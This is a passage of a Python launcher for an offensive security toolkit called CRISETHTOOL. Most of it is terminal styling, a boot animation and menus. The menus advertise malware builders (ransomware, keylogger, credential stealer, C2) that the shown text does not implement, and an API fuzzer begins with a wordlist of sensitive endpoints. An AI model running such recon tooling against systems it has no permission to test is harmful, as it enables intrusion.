#!/usr/bin/env python3
"""
CRISETHTOOL GUI  v4.0  ─  Standalone single-file launcher
All tool logic is bundled. Just run:  python3 crisethtool_gui.py
"""

import sys, os, io, threading, queue, builtins, time
import tkinter as tk
from tkinter import ttk, scrolledtext, simpledialog, messagebox
from datetime import datetime

# ── suppress the terminal boot animation ──────────────────────────────────
os.environ["NOBOOT"] = "1"

# ══════════════════════════════════════════════════════════════════════════
#  INLINE TOOL CORE (crisethtool_no_gui.py bundled below)
# ══════════════════════════════════════════════════════════════════════════

import socket, requests, json, os, sys, re, base64, hashlib
import threading, concurrent.futures, urllib.parse, platform
import subprocess, random, string, ipaddress, time, math, shutil
from datetime import datetime
from collections import defaultdict
from urllib.parse import urljoin, urlparse

# ══════════════════════════════════════════════════════════════
#  TERMINAL PALETTE
# ══════════════════════════════════════════════════════════════

class C:
    # Standard
    HEADER  = '\033[95m'
    BLUE    = '\033[94m'
    CYAN    = '\033[96m'
    GREEN   = '\033[92m'
    YELLOW  = '\033[93m'
    RED     = '\033[91m'
    END     = '\033[0m'
    BOLD    = '\033[1m'
    DIM     = '\033[2m'
    # Extended 256-colour accents
    ORANGE  = '\033[38;5;208m'
    PURPLE  = '\033[38;5;135m'
    PINK    = '\033[38;5;198m'
    TEAL    = '\033[38;5;43m'
    LIME    = '\033[38;5;154m'
    BLOOD   = '\033[38;5;160m'
    GHOST   = '\033[38;5;240m'
    WHITE   = '\033[97m'
    # Backgrounds
    BG_RED  = '\033[41m'
    BG_BLK  = '\033[40m'

# Alias so existing code using "Colors.X" still works
class Colors:
    HEADER = C.HEADER; BLUE = C.BLUE; CYAN = C.CYAN
    GREEN  = C.GREEN;  YELLOW = C.YELLOW; RED = C.RED
    END    = C.END;    BOLD = C.BOLD

def _cmd_exists(cmd):
    return shutil.which(cmd) is not None

def clr():
    os.system('cls' if os.name == 'nt' else 'clear')

W = shutil.get_terminal_size((100, 40)).columns

# ══════════════════════════════════════════════════════════════
#  UI PRIMITIVES
# ══════════════════════════════════════════════════════════════

def _box(text, color=C.CYAN, width=None):
    w = (width or min(W, 78)) - 2
    line = '─' * w
    print(f"{color}┌{line}┐")
    for row in text if isinstance(text, list) else [text]:
        pad = w - len(row)
        print(f"│ {row}{' ' * max(0,pad-1)}│")
    print(f"└{line}┘{C.END}")

def _hdr(title, sub="", color=C.CYAN):
    w = min(W, 78)
    bar = '━' * w
    print(f"\n{color}{bar}")
    print(f"  {C.BOLD}{C.WHITE}{title}{C.END}{color}  {C.GHOST}{sub}{C.END}")
    print(f"{color}{bar}{C.END}\n")

def _tag(label, color=C.CYAN):
    return f"{color}[{label}]{C.END}"

def _ok(msg):   print(f"  {C.GREEN}✔  {msg}{C.END}")
def _warn(msg): print(f"  {C.YELLOW}⚠  {msg}{C.END}")
def _crit(msg): print(f"  {C.BLOOD}✘  {msg}{C.END}")
def _info(msg): print(f"  {C.GHOST}›  {msg}{C.END}")

def _sep(color=C.GHOST):
    print(f"{color}{'─' * min(W,78)}{C.END}")

def _spinner(msg, secs=1.2):
    frames = ['⠋','⠙','⠹','⠸','⠼','⠴','⠦','⠧','⠇','⠏']
    t0 = time.time()
    i  = 0
    while time.time()-t0 < secs:
        print(f"\r  {C.CYAN}{frames[i % len(frames)]}{C.END}  {msg}", end='', flush=True)
        time.sleep(0.08); i += 1
    print(f"\r{' '*60}\r", end='')

def _typing(text, delay=0.018):
    for ch in text:
        sys.stdout.write(ch); sys.stdout.flush()
        time.sleep(delay)
    print()

# ══════════════════════════════════════════════════════════════
#  MODULE WRAPPER  ─  run any tool with a header + auto-clear
# ══════════════════════════════════════════════════════════════

TOOL_META = {
    # (section_tag, tool_name)
    '73':  ('API',    'API Endpoint Fuzzer'),
    '74':  ('API',    'REST API Auth Bypass Tester'),
    '75':  ('API',    'GraphQL Introspection + Field Dumper'),
    '76':  ('API',    'Rate Limit Tester + Bypass'),
    '77':  ('API',    'Mass Assignment Tester'),
    '78':  ('API',    'IDOR / BOLA Tester'),
    '79':  ('API',    'API Key Leak Scanner'),
    '80':  ('API',    'Open Redirect Tester'),
    '81':  ('AD/SMB', 'SMB Share Enumerator'),
    '82':  ('AD/SMB', 'LDAP Anonymous Bind Tester'),
    '83':  ('AD/SMB', 'Kerberoastable Account Finder'),
    '84':  ('AD/SMB', 'RPC Endpoint Mapper'),
    '85':  ('AD/SMB', 'SNMP Community String Brute Forcer'),
    '86':  ('AD/SMB', 'NTLM Hash Capture Guide (Responder)'),
    '87':  ('AD/SMB', 'AD Password Sprayer'),
    '88':  ('POST-EX','Linux PrivEsc Checklist'),
    '89':  ('POST-EX','Windows PrivEsc Checklist'),
    '90':  ('POST-EX','Credential File Hunter'),
    '91':  ('POST-EX','Network Pivot Mapper'),
    '92':  ('POST-EX','Process & Service Auditor'),
    '93':  ('POST-EX','Sensitive Data Pattern Scanner'),
    '94':  ('ADV-RECON','Certificate Transparency Monitor'),
    '95':  ('ADV-RECON','Email Pattern Guesser + SMTP Verify'),
    '96':  ('ADV-RECON','SSTI Tester'),
    '97':  ('ADV-RECON','XXE Payload Generator'),
    '98':  ('ADV-RECON','HTTP Request Smuggling Probe'),
    '99':  ('ADV-RECON','CVE Lookup (NVD API)'),
    '100': ('ADV-RECON','CVSS v3.1 Score Calculator'),
    '101': ('ENCODE', 'Multi-Layer Payload Encoder'),
    '102': ('ENCODE', 'URL / Unicode / HTML Encoder'),
    '103': ('ENCODE', 'Shell Command Obfuscator'),
    '104': ('ENCODE', 'Targeted Wordlist Builder'),
    '105': ('BLACKHAT', 'Ransomware Builder'),
    '106': ('BLACKHAT', 'Keylogger Builder'),
    '107': ('BLACKHAT', 'Botnet Builder'),
    '108': ('BLACKHAT', 'Crypto Mining Malware'),
    '109': ('BLACKHAT', 'Credential Stealer'),
    '110': ('BLACKHAT', 'Network Spreader'),
    '111': ('BLACKHAT', 'Rootkit Builder'),
    '112': ('BLACKHAT', 'Worm Generator'),
    '113': ('BLACKHAT', 'DDoS Toolkit'),
    '114': ('BLACKHAT', 'Exploit Kit Builder'),
    '115': ('BLACKHAT', 'Backdoor Factory'),
    '116': ('BLACKHAT', 'Spyware Suite'),
    '117': ('BLACKHAT', 'Social Engineering Toolkit'),
    '118': ('BLACKHAT', 'Wireless Attacks'),
    '119': ('BLACKHAT', 'Mobile Malware'),
    '120': ('BLACKHAT', 'Zero-Day Exploit Generator'),
    '121': ('BLACKHAT', 'APT Simulator'),
    '122': ('BLACKHAT', 'Fileless Malware Builder'),
    '123': ('BLACKHAT', 'Browser Exploitation Framework'),
    '124': ('BLACKHAT', 'IoT Malware Generator'),
    '125': ('BLACKHAT', 'Supply Chain Attack Toolkit'),
    '126': ('BLACKHAT', 'Advanced Keylogger Framework'),
    '127': ('BLACKHAT', 'Polymorphic Malware Generator'),
    '128': ('BLACKHAT', 'C2 Server Builder'),
    '129': ('BLACKHAT', 'Anti-Forensic Toolkit'),
    '130': ('BLACKHAT', 'Zero-Knowledge Exploit Database'),
    '131': ('BLACKHAT', 'Advanced Phishing Framework'),
    '132': ('BLACKHAT', 'Cryptocurrency Theft Toolkit'),
    '133': ('BLACKHAT', 'ICS Malware Generator'),
    '134': ('BLACKHAT', 'Cloud Exploitation Framework'),
    '135': ('BLACKHAT', 'AI-Powered Attack Generator'),
}

SECTION_COLORS = {
    'API':    C.CYAN,
    'AD/SMB': C.ORANGE,
    'POST-EX':C.BLOOD,
    'RECON':  C.PURPLE,
    'ENCODE': C.LIME,
    'BLACKHAT': Colors.RED,
}

def run_module(key, fn):
    clr()
    section, name = TOOL_META.get(key, ('TOOL', fn.__name__))
    col = SECTION_COLORS.get(section, C.CYAN)
    w = min(W, 78)
    bar = '═' * w

    # Top chrome
    print(f"\n{col}{bar}")
    print(f"  {C.BOLD}{C.WHITE}[{section}] {name}{col}  {C.GHOST}#{key}{C.END}")
    print(f"{col}{bar}{C.END}\n")

    _spinner(f"Initialising {name}...", 0.4)

    ts = datetime.now().strftime('%H:%M:%S')
    print(f"  {C.GHOST}Started {ts}  ·  Ctrl+C to abort{C.END}\n")
    _sep()
    print()

    try:
        fn()
    except KeyboardInterrupt:
        print(f"\n\n  {C.YELLOW}⚠  Aborted by user{C.END}")
    except Exception as e:
        print(f"\n  {C.RED}✘  Runtime error: {e}{C.END}")

    # Bottom chrome
    elapsed = (datetime.now() - datetime.strptime(ts,'%H:%M:%S')).seconds
    print(f"\n{col}{'─'*w}{C.END}")
    print(f"  {C.GHOST}Module finished · {datetime.now().strftime('%H:%M:%S')} · {elapsed}s{C.END}")
    print(f"{col}{'═'*w}{C.END}\n")

    input(f"  {C.GHOST}[ press Enter to return to menu ]{C.END} ")
    clr()

# ══════════════════════════════════════════════════════════════
#  ANIMATED BOOT BANNER
# ══════════════════════════════════════════════════════════════


# ══════════════════════════════════════════════════════════════════════════════
#  CRISETHTOOL  ─  LOGO, BOOT, MENU, SHELL
# ══════════════════════════════════════════════════════════════════════════════

# ─── True-colour gradient helpers ─────────────────────────────────────────
def _rgb(r, g, b):
    return f'\033[38;2;{r};{g};{b}m'

def _bg(r, g, b):
    return f'\033[48;2;{r};{g};{b}m'

def _grad_line(text, c1, c2):
    if not text: return ''
    n = max(len(text)-1, 1)
    out = ''
    for i, ch in enumerate(text):
        t = i/n
        r = int(c1[0]+(c2[0]-c1[0])*t)
        g2 = int(c1[1]+(c2[1]-c1[1])*t)
        b = int(c1[2]+(c2[2]-c1[2])*t)
        out += _rgb(r,g2,b)+ch
    return out+C.END

# ─── Logo lines ────────────────────────────────────────────────────────────
LOGO_LINES = [
" ██████╗██████╗ ██╗███████╗███████╗████████╗██╗  ██╗████████╗ ██████╗  ██████╗ ██╗     ",
"██╔════╝██╔══██╗██║██╔════╝██╔════╝╚══██╔══╝██║  ██║╚══██╔══╝██╔═══██╗██╔═══██╗██║     ",
"██║     ██████╔╝██║███████╗█████╗     ██║   ███████║   ██║   ██║   ██║██║   ██║██║     ",
"██║     ██╔══██╗██║╚════██║██╔══╝     ██║   ██╔══██║   ██║   ██║   ██║██║   ██║██║     ",
"╚██████╗██║  ██║██║███████║███████╗   ██║   ██║  ██║   ██║   ╚██████╔╝╚██████╔╝███████╗",
" ╚═════╝╚═╝  ╚═╝╚═╝╚══════╝╚══════╝   ╚═╝   ╚═╝  ╚═╝   ╚═╝    ╚═════╝  ╚═════╝ ╚══════╝",
]

# ─── Matrix rain ────────────────────────────────────────────────────────────
_MCHARS = "ｦｧｨｩｪｫｬｭｮｯｰｱｲｳｴｵｶｷｸｹｺｻｼｽｾｿﾀﾁﾂﾃﾄﾅﾆﾇﾈﾉﾊﾋﾌﾍﾎﾏﾐﾑﾒﾓﾔﾕﾖﾗﾘﾙﾚﾛﾜﾝ01"

def _matrix_rain(cols=88, duration=0.55):
    import random as _r
    t0 = time.time()
    while time.time()-t0 < duration:
        line = ''
        for _ in range(cols):
            q = _r.random()
            if   q > 0.93: line += _rgb(180,255,180)+_r.choice(_MCHARS)
            elif q > 0.70: line += _rgb(0,210,0)    +_r.choice(_MCHARS)
            elif q > 0.40: line += _rgb(0,120,0)    +_r.choice(_MCHARS)
            else:          line += _rgb(0,35,0)      +_r.choice(_MCHARS)
        print(line+C.END)
        time.sleep(0.05)

# ─── Glitch flash ───────────────────────────────────────────────────────────
def _glitch(passes=3):
    import random as _r
    GCHARS = "▓▒░╳╬╫╪┼┤├┬┴"
    PALETTES = [
        ((255,0,80),(255,80,0)),
        ((0,255,200),(0,80,255)),
        ((255,200,0),(200,0,255)),
        ((255,0,180),(0,220,255)),
    ]
    for _ in range(passes):
        clr()
        c1,c2 = _r.choice(PALETTES)
        for line in LOGO_LINES:
            gl = ''.join(_r.choice(GCHARS) if _r.random()<0.04 else ch for ch in line)
            print(_grad_line(gl, c1, c2))
        time.sleep(0.06)

# ─── Scanline reveal ────────────────────────────────────────────────────────
def _scanline():
    import random as _r
    GRADS = [((0,220,255),(160,0,255)),((255,60,0),(255,0,180)),((0,255,100),(0,180,255))]
    c1,c2 = _r.choice(GRADS)
    printed = []
    for line in LOGO_LINES:
        printed.append(_grad_line(line, c1, c2))
        clr()
        for p in printed[:-1]: print(p)
        print(_grad_line(line,(255,255,255),c2))
        time.sleep(0.07)
    clr()
    for l in printed: print(l)

# ─── Holographic shimmer ────────────────────────────────────────────────────
def _shimmer(passes=5):
    WAVES = [
        [(255,0,100),(255,120,0),(255,255,0),(0,255,120),(0,200,255),(120,0,255)],
        [(0,255,255),(0,180,255),(0,80,255),(120,0,255),(200,0,255),(255,0,200)],
    ]
    for p in range(passes):
        clr()
        wave = WAVES[p%2]
        shift = p*14
        for line in LOGO_LINES:
            out = ''
            for i,ch in enumerate(line):
                wi = (i+shift)%(len(wave)*20)
                ci = wi//20
                t  = (wi%20)/20
                ca,cb = wave[ci%len(wave)], wave[(ci+1)%len(wave)]
                r = int(ca[0]+(cb[0]-ca[0])*t)
                g2= int(ca[1]+(cb[1]-ca[1])*t)
                b = int(ca[2]+(cb[2]-ca[2])*t)
                out += _rgb(r,g2,b)+ch
            print(out+C.END)
        time.sleep(0.09)

# ─── Progress bar ───────────────────────────────────────────────────────────
def _loading_bar(label, width=46, duration=1.2):
    steps = 32
    for i in range(steps+1):
        pct  = i/steps
        done = int(pct*width)
        bar  = '█'*done + '░'*(width-done)
        r    = int(255*(1-pct)); g = int(255*pct)
        col  = _rgb(r,g,80)
        print(f"\r  {C.GHOST}{label}{C.END}  {col}[{bar}]{C.END}  {C.WHITE}{int(pct*100):3d}%{C.END}",
              end='', flush=True)
        time.sleep(duration/steps)
    print(f"\r{' '*80}\r", end='')

# ─── Animated init steps ────────────────────────────────────────────────────
_INIT_STEPS = [
    "Loading cryptographic modules",
    "Initialising network stack     ",
    "Calibrating payload generators ",
    "Configuring stealth mode       ",
    "Warming up scanners            ",
]
def _animated_init():
    frames = ['⣾','⣽','⣻','⢿','⡿','⣟','⣯','⣷']
    for step in _INIT_STEPS:
        t0 = time.time(); i = 0
        while time.time()-t0 < 0.28:
            print(f"\r  {_rgb(0,200,255)}{frames[i%len(frames)]}{C.END}  {C.GHOST}{step}...{C.END}",
                  end='', flush=True)
            time.sleep(0.07); i+=1
        print(f"\r  {_rgb(0,255,120)}✔{C.END}  {C.GHOST}{step}{C.END}{'':30}")

# ─── Tagline ─────────────────────────────────────────────────────────────────
def _tagline():
    lines = [
        (" ◈  C R I S E T H T O O L  ─  E T H I C A L  H A C K I N G  T O O L K I T  v 4 . 0  ◈ ", (0,200,255),(255,0,200)),
        (" A P I  ·  A D / S M B  ·  P O S T - E X  ·  R E C O N  ·  P A Y L O A D  E N C O D E ", (200,0,255),(0,220,120)),
    ]
    print()
    for txt,c1,c2 in lines:
        pad = max(0,(min(W,92)-len(txt))//2)
        print(' '*pad+_grad_line(txt,c1,c2))
    print()

# ══════════════════════════════════════════════════════════════════════════════
#  BOOT SEQUENCE
# ══════════════════════════════════════════════════════════════════════════════

def boot_sequence():
    clr()
    _matrix_rain(duration=0.5)
    _glitch(passes=3)
    _scanline()
    _shimmer(passes=5)

    # Final steady logo
    clr()
    GRADS_PER_ROW = [
        ((0,220,255),(100,0,255)),
        ((100,0,255),(255,0,200)),
        ((255,0,200),(255,100,0)),
        ((255,100,0),(0,220,255)),
        ((0,220,255),(0,180,255)),
        ((0,180,255),(200,0,255)),
    ]
    for i,line in enumerate(LOGO_LINES):
        print(_grad_line(line, *GRADS_PER_ROW[i%len(GRADS_PER_ROW)]))

    _tagline()

    # Info strip
    w    = min(W,92)
    ts   = datetime.now().strftime('%Y-%m-%d  %H:%M:%S')
    user = os.environ.get('USER',os.environ.get('USERNAME','operator'))
    try:
        s=socket.socket(socket.AF_INET,socket.SOCK_DGRAM); s.connect(("8.8.8.8",80))
        my_ip=s.getsockname()[0]; s.close()
    except: my_ip='offline'
    bar = f"  {user}@{platform.node()}  ·  {my_ip}  ·  {platform.system()}  ·  {ts}  "
    print(_bg(15,15,25)+_rgb(100,100,140)+bar+' '*max(0,w-len(bar))+C.END)
    print()

    # Section pills
    pills=[('API',(0,220,255),'73-80'),('AD/SMB',(255,140,0),'81-87'),
           ('POST-EX',(220,0,60),'88-93'),('RECON',(180,0,255),'94-100'),
           ('ENCODE',(100,255,0),'101-104')]
    row='  '
    for name,(r,g,b),rng in pills:
        row+=f"{_rgb(r,g,b)}▐{C.BOLD}{C.WHITE} {name} {C.END}{_rgb(r,g,b)}▌{C.END}  {C.GHOST}{rng}{C.END}   "
    print(row); print()

    # Warning box
    ww = w-4
    bline = '─'*ww
    print(f"  {_rgb(255,30,30)}╔{bline}╗")
    m1 = "  ⚠   AUTHORIZED SECURITY TESTING ONLY   ⚠  "
    m2 = "  Unauthorized access is a criminal offence.  Obtain written permission before testing.  "
    p1 = max(0, ww-len(m1)-1); p2 = max(0, ww-len(m2)-1)
    print(f"  ║{C.END}{_rgb(255,120,0)}{C.BOLD}{m1}{C.END}{_rgb(255,30,30)}{' '*p1}║")
    print(f"  ║{C.END}{_rgb(200,200,200)}{m2}{_rgb(255,30,30)}{' '*p2}║")
    print(f"  ╚{bline}╝{C.END}"); print()

    _typing(f"  {C.GHOST}Type {C.END}{C.BOLD}{C.WHITE}AGREE{C.END}{C.GHOST} and press Enter to access CRISETHTOOL...{C.END}  ", delay=0.023)
    ans = input(f"  {_rgb(0,220,255)}❯ {C.END}").strip().upper()
    if ans != "AGREE":
        clr()
        print(f"\n  {_rgb(255,120,0)}⚡  Access denied. Stay ethical.{C.END}\n")
        sys.exit(0)

    print()
    _animated_init()
    print()
    _loading_bar("Arming CRISETHTOOL", width=46, duration=1.2)
    clr()

# ══════════════════════════════════════════════════════════════════════════════
#  TOOL META + MODULE WRAPPER
# ══════════════════════════════════════════════════════════════════════════════

TOOL_META = {
    '73':('API','API Endpoint Fuzzer'),             '74':('API','REST API Auth Bypass Tester'),
    '75':('API','GraphQL Introspection + Field Dumper'),'76':('API','Rate Limit Tester + Bypass'),
    '77':('API','Mass Assignment Tester'),           '78':('API','IDOR / BOLA Tester'),
    '79':('API','API Key Leak Scanner'),             '80':('API','Open Redirect Tester'),
    '81':('AD/SMB','SMB Share Enumerator'),          '82':('AD/SMB','LDAP Anonymous Bind Tester'),
    '83':('AD/SMB','Kerberoastable Account Finder'), '84':('AD/SMB','RPC Endpoint Mapper'),
    '85':('AD/SMB','SNMP Community String Bruteforcer'),'86':('AD/SMB','NTLM Hash Capture Guide'),
    '87':('AD/SMB','AD Password Sprayer'),
    '88':('POST-EX','Linux PrivEsc Checklist'),      '89':('POST-EX','Windows PrivEsc Checklist'),
    '90':('POST-EX','Credential File Hunter'),        '91':('POST-EX','Network Pivot Mapper'),
    '92':('POST-EX','Process & Service Auditor'),     '93':('POST-EX','Sensitive Data Scanner'),
    '94':('ADV-RECON','Certificate Transparency Monitor'),'95':('ADV-RECON','Email Pattern Guesser + SMTP'),
    '96':('ADV-RECON','SSTI Tester'),                    '97':('ADV-RECON','XXE Payload Generator'),
    '98':('ADV-RECON','HTTP Request Smuggling Probe'),   '99':('ADV-RECON','CVE Lookup (NVD API)'),
    '100':('ADV-RECON','CVSS v3.1 Score Calculator'),
    '101':('ENCODE','Multi-Layer Payload Encoder'),  '102':('ENCODE','URL / Unicode / HTML Encoder'),
    '103':('ENCODE','Shell Command Obfuscator'),     '104':('ENCODE','Targeted Wordlist Builder'),
}

SECTION_GRAD = {
    'API':    ((0,220,255),(0,120,255)),
    'AD/SMB': ((255,140,0),(255,60,0)),
    'POST-EX':((255,0,80),(180,0,0)),
    'ADV-RECON':((200,0,255),(100,0,200)),
    'ENCODE': ((120,255,0),(0,200,80)),
}

def run_module(key, fn):
    clr()
    section, name = TOOL_META.get(key,('TOOL',fn.__name__))
    c1,c2 = SECTION_GRAD.get(section,((0,200,255),(200,0,255)))
    w = min(W,92)

    # Header
    print(_grad_line('▄'*w, c1, c2))
    pill    = f" {section} "
    info    = f"  ·  {name}  "
    num     = f"  #{key}  "
    full    = pill+info+' '*max(0,w-len(pill+info+num))+num
    print(_grad_line(full, c1, c2))
    print(_grad_line('▀'*w, c1, c2))
    print()

    ts_start = datetime.now()
    user = os.environ.get('USER',os.environ.get('USERNAME','op'))
    print(f"  {_rgb(70,70,90)}[ {ts_start.strftime('%H:%M:%S')} ]  {user}  ·  Ctrl+C to abort{C.END}\n")
    print(_grad_line('─'*w, c1, c2)); print()

    try:
        fn()
    except KeyboardInterrupt:
        print(f"\n\n  {_rgb(255,200,0)}⚡  Interrupted{C.END}")
    except Exception as e:
        print(f"\n  {_rgb(255,40,40)}✘  Runtime error: {e}{C.END}")

    elapsed = (datetime.now()-ts_start).seconds
    print()
    print(_grad_line('─'*w, c1, c2))
    done = f"  ✔  {name}  ·  {elapsed}s elapsed  ·  {datetime.now().strftime('%H:%M:%S')}  "
    print(_grad_line(done+' '*max(0,w-len(done)), c2, c1))
    print(_grad_line('▀'*w, c1, c2)); print()
    input(f"  {_rgb(60,60,80)}[ press Enter to return to menu ]{C.END}")
    clr()

# ══════════════════════════════════════════════════════════════════════════════
#  MENU
# ══════════════════════════════════════════════════════════════════════════════

SECTIONS = [
    {'key':'API',    'title':'API Security Testing',         'g':((0,220,255),(0,120,255)),
     'items':[('73','API Endpoint Fuzzer'),('74','REST API Auth Bypass'),
              ('75','GraphQL Introspection + Field Dump'),('76','Rate Limit Tester + Bypass'),
              ('77','Mass Assignment Tester'),('78','IDOR / BOLA Tester'),
              ('79','API Key Leak Scanner (HTML+JS)'),('80','Open Redirect Tester')]},
    {'key':'AD/SMB', 'title':'Active Directory / SMB Recon', 'g':((255,140,0),(255,60,0)),
     'items':[('81','SMB Share Enumerator'),('82','LDAP Anonymous Bind Tester'),
              ('83','Kerberoastable Account Finder'),('84','RPC Endpoint Mapper'),
              ('85','SNMP Community String Bruteforcer'),('86','NTLM Hash Capture Guide'),
              ('87','AD Password Sprayer (lockout-safe)')]},
    {'key':'POST-EX','title':'Post-Exploitation Recon',      'g':((255,0,80),(180,0,0)),
     'items':[('88','Linux PrivEsc Checklist (live)'),('89','Windows PrivEsc Checklist (live)'),
              ('90','Credential File Hunter'),('91','Network Pivot Mapper'),
              ('92','Process & Service Auditor'),('93','Sensitive Data Scanner')]},
    {'key':'ADV-RECON','title':'Advanced Recon & Vuln Testing','g':((200,0,255),(100,0,200)),
     'items':[('94','Certificate Transparency Monitor'),('95','Email Pattern Guesser + SMTP'),
              ('96','SSTI Tester'),('97','XXE Payload Generator'),
              ('98','HTTP Request Smuggling Probe'),('99','CVE Lookup (NVD API)'),
              ('100','CVSS v3.1 Score Calculator')]},
    {'key':'ENCODE', 'title':'Payload Encoder / Obfuscator', 'g':((120,255,0),(0,200,80)),
     'items':[('101','Multi-Layer Payload Encoder'),('102','URL / Unicode / HTML Encoder'),
              ('103','Shell Command Obfuscator (bash+PS)'),
              ('104','Targeted Wordlist Builder from OSINT')]},
    {'key': 'BLACKHAT',
     'title': 'BlackHat Tools (105-135)',
     'g': ((255, 0, 0), (128, 0, 0)),
     'items': [
         ('105', 'Ransomware Builder'),
         ('106', 'Keylogger Builder'),
         ('107', 'Botnet Builder'),
         ('108', 'Crypto Mining Malware'),
         ('109', 'Credential Stealer'),
         ('110', 'Network Spreader'),
         ('111', 'Rootkit Builder'),
         ('112', 'Worm Generator'),
         ('113', 'DDoS Toolkit'),
         ('114', 'Exploit Kit Builder'),
         ('115', 'Backdoor Factory'),
         ('116', 'Spyware Suite'),
         ('117', 'Social Engineering Toolkit'),
         ('118', 'Wireless Attacks'),
         ('119', 'Mobile Malware'),
         ('120', 'Zero-Day Exploit Generator'),
         ('121', 'APT Simulator'),
         ('122', 'Fileless Malware Builder'),
         ('123', 'Browser Exploitation Framework'),
         ('124', 'IoT Malware Generator'),
         ('125', 'Supply Chain Attack Toolkit'),
         ('126', 'Advanced Keylogger Framework'),
         ('127', 'Polymorphic Malware Generator'),
         ('128', 'C2 Server Builder'),
         ('129', 'Anti-Forensic Toolkit'),
         ('130', 'Zero-Knowledge Exploit Database'),
         ('131', 'Advanced Phishing Framework'),
         ('132', 'Cryptocurrency Theft Toolkit'),
         ('133', 'ICS Malware Generator'),
         ('134', 'Cloud Exploitation Framework'),
         ('135', 'AI-Powered Attack Generator')
     ]
    }
]

def _panel(sec, pw):
    c1,c2 = sec['g']
    iw = pw-2
    def G(t): return _grad_line(t,c1,c2)
    rows=[]
    hdr = f" {sec['key']} ─ {sec['title']} "
    rows.append(G('┌'+'─'*iw+'┐'))
    rows.append(G('│')+C.BOLD+C.WHITE+hdr+C.END+_rgb(*c2)+'─'*max(0,iw-len(hdr))+G('│'))
    rows.append(G('├'+'─'*iw+'┤'))
    for k,nm in sec['items']:
        pill  = _grad_line(f' {k:>3} ',c1,c2)
        raw   = f'  {k:>3}  {nm}'
        pad   = max(0,iw-len(raw)-1)
        rows.append(G('│')+pill+C.END+f' {nm}'+' '*pad+G('│'))
    rows.append(G('└'+'─'*iw+'┘'))
    return rows

def draw_menu():
    w = min(W,96)
    # Status bar
    ts   = datetime.now().strftime('%Y-%m-%d  %H:%M:%S')
    user = os.environ.get('USER',os.environ.get('USERNAME','op'))
    try:
        s=socket.socket(socket.AF_INET,socket.SOCK_DGRAM);s.connect(("8.8.8.8",80))
        my_ip=s.getsockname()[0];s.close()
    except: my_ip='offline'
    sb = f"  ◈  CRISETHTOOL v4.0  ◈  {user}@{platform.node()}  ·  {my_ip}  ·  {ts}  "
    print(_grad_line(sb+' '*max(0,w-len(sb)),(0,180,255),(200,0,255)))
    print()

    # Mini logo
    MGRADS=[((0,220,255),(100,0,255)),((100,0,255),(255,0,200)),((255,0,200),(255,100,0)),
            ((255,100,0),(0,220,255)),((0,220,255),(0,180,255)),((0,180,255),(200,0,255))]
    for i,line in enumerate(LOGO_LINES):
        print(_grad_line(line,*MGRADS[i%len(MGRADS)]))
    print()

    # Panels — 2 columns
    pw = (w-6)//2
    pairs = [(SECTIONS[i],SECTIONS[i+1] if i+1<len(SECTIONS) else None)
             for i in range(0,len(SECTIONS),2)]
    blank = ' '*(pw+2)
    for lsec,rsec in pairs:
        ll = _panel(lsec,pw)
        rl = _panel(rsec,pw) if rsec else []
        for i in range(max(len(ll),len(rl))):
            ls = ll[i] if i<len(ll) else blank
            rs = rl[i] if i<len(rl) else blank
            print(f"  {ls}  {rs}")
        print()

    # Command bar
    cb = "  [ 0 ] Exit   [ ? ] Help   [ h ] History   [ 73-104 ] Run tool  "
    print(_bg(12,12,22)+_rgb(70,70,110)+cb+' '*max(0,w-len(cb))+C.END)
    print()

# ══════════════════════════════════════════════════════════════════════════════
#  HELP + HISTORY
# ══════════════════════════════════════════════════════════════════════════════

_history = []

def show_help():
    clr()
    w = min(W,90)
    print(_grad_line('▄'*w,(0,200,255),(200,0,255)))
    print(_grad_line(f"  CRISETHTOOL  ─  HELP  ",(0,200,255),(200,0,255)))
    print(_grad_line('▀'*w,(0,200,255),(200,0,255)));print()
    rows=[("0","Exit cleanly"),("73-104","Run a specific tool by number"),
          ("?","Show this help"),("h","Session history"),
          ("Ctrl+C","Abort running module"),("",""),
          ("⚡","NOBOOT=1 skips the boot animation"),
          ("⚡","python3 crisethtool.py 2>&1 | tee run.log"),
          ("⚡","Findings auto-append to engagement.json")]
    for k,v in rows:
        if not k: print()
        elif k=='⚡': print(f"  {_rgb(120,255,0)}⚡  {C.END}{_rgb(180,180,180)}{v}{C.END}")
        else: print(f"  {_grad_line(f'{k:<12}',(0,200,255),(200,0,255))}  {_rgb(220,220,220)}{v}{C.END}")
    print()
    input(f"  {_rgb(50,50,70)}[ press Enter to return ]{C.END}  ")
    clr()

def show_history():
    clr()
    w = min(W,90)
    print(_grad_line('▄'*w,(200,0,255),(0,200,255)))
    print(_grad_line(f"  SESSION HISTORY  ─  {len(_history)} tools run  ",(200,0,255),(0,200,255)))
    print(_grad_line('▀'*w,(200,0,255),(0,200,255)));print()
    if not _history:
        print(f"  {_rgb(60,60,80)}No tools run yet this session.{C.END}\n")
    else:
        for i,(ts,key,sec,nm) in enumerate(_history,1):
            c1,c2=SECTION_GRAD.get(sec,((0,200,255),(200,0,255)))
            print(f"  {_rgb(50,50,70)}{i:>3}.  {ts}{C.END}  {_grad_line(f'[{sec}]',c1,c2)}  {_rgb(210,210,210)}#{key}  {nm}{C.END}")
    print()
    input(f"  {_rgb(50,50,70)}[ press Enter to return ]{C.END}  ")
    clr()

# ══════════════════════════════════════════════════════════════════════════════
#  API SECURITY (73-80)
# ══════════════════════════════════════════════════════════════════════════════

def api_endpoint_fuzzer():
    """73. API Endpoint Fuzzer"""
    base_url = input(f"{Colors.CYAN}Base API URL (e.g. https://api.example.com): {Colors.END}").rstrip("/")
    version  = input(f"{Colors.CYAN}API version prefix (e.g. v1, or blank): {Colors.END}").strip()
    auth_hdr = input(f"{Colors.CYAN}Auth header value (e.g. 'Bearer TOKEN', or blank): {Colors.END}").strip()
    prefix   = f"/{version}" if version else ""

    ENDPOINTS = [
        "/users","/user","/accounts","/account","/admin","/admins",
        "/auth","/login","/logout","/register","/signup","/me","/profile",
        "/settings","/config","/configuration",
        "/tokens","/token","/refresh","/api-key","/apikey",
        "/health","/status","/ping","/version","/info","/debug",
        "/metrics","/logs","/log","/audit",
        "/files","/file","/upload","/uploads","/download",
        "/orders","/order","/cart","/checkout","/payment","/payments",
        "/products","/product","/items","/item","/inventory",
        "/messages","/message","/notifications","/notification",
        "/search","/query","/graphql","/api",
        "/swagger.json","/swagger/v1/swagger.json","/openapi.json",
        "/api-docs","/.well-known/openid-configuration",
        "/actuator","/actuator/health","/actuator/env",
        "/server-status","/server-info",
        "/_cat/indices","/_nodes","/console",
    ]

    headers = {"User-Agent":"Mozilla/5.0","Accept":"application/json"}
    if auth_hdr:
        headers["Authorization"] = auth_hdr

